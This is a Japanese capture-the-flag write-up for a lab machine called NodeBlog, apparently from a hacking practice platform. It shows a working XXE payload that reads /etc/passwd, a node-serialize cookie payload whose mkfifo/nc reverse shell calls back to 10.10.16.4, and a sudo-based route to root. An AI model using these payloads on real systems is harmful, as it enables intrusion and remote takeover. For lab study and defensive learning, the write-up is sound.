# NodeBlog

| | |
|---|---|
| OS | Linux (Ubuntu) |
| Difficulty | Medium |
| 攻略日 | 2026-06 |
| 主要テクニック | XXE によるファイル読み取り / node-serialize の安全でないデシリアライゼーションによるRCE / sudo ALL による権限昇格 |

## Recon

ポートは 22, 5000。5000 は Node.js 製のブログ。ログイン画面で admin は存在（パスワード誤りと出て user enumeration 可能）。ffuf で `/articles/new`（記事の新規投稿）を発見。

## Foothold

### XXE（記事アップロード）

記事投稿は XML を受け付ける。DOCTYPE で外部エンティティを宣言し、ファイルを読み出す。

```xml
<?xml version="1.0"?>
<!DOCTYPE post [ <!ENTITY company SYSTEM "file:///etc/passwd"> ]>
<post><title>x</title><description>&company;</description><markdown>x</markdown></post>
```

`/etc/passwd` やアプリのソース（`/opt/blog`）を読み、認証クッキーの処理に **node-serialize の安全でないデシリアライゼーション**があることを確認。

### node-serialize デシリアライゼーション RCE

`auth` クッキーがそのままデシリアライズされる。`_$$ND_FUNC$$_` 形式の関数を仕込むと、デシリアライズ時に即時実行 (`()`) される。

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 10.10.16.4 1234 >/tmp/f',function(e,s,t){})}()"}
```

これをURLエンコードして `auth` クッキーにセットしてリクエストすると、admin としてリバースシェルを取得。

![](../img/NodeBlog_10.png)

> 補足: `node-serialize` の `unserialize()` は `_$$ND_FUNC$$_` を関数として復元する。末尾に `()` を付けると復元と同時に実行される。信頼できない入力をデシリアライズする実装の典型的な穴。

### MongoDB から admin パスワード

ローカルの MongoDB に接続し、users コレクションから admin のパスワードを取得。

```
mongo --host mongodb://localhost:27017
> db.users.find()   # admin : <REDACTED>
```

## Privilege Escalation

取得したパスワードで `sudo -l` を確認すると、すべて許可されている。

```
$ sudo -l
User admin may run the following commands on nodeblog:
    (ALL : ALL) ALL
```

`sudo su` で root。

![](../img/NodeBlog_05.png)

> 補足: `(ALL:ALL) ALL` はパスワードさえ分かれば完全な root。foothold 後に取得した認証情報を `sudo -l` に当てるのは必須の確認。

## Lessons Learned

- XML を受け付ける箇所は XXE を試す。外部エンティティでローカルファイル（ソース・/etc/passwd）を読み、次の脆弱性の足がかりにする。
- `node-serialize` の `unserialize()` に信頼できない入力（クッキー等）が渡る実装は RCE。`_$$ND_FUNC$$_...()` で即時実行。
- 取得した認証情報は必ず `sudo -l` に当てる。`(ALL) ALL` ならそれだけで root。
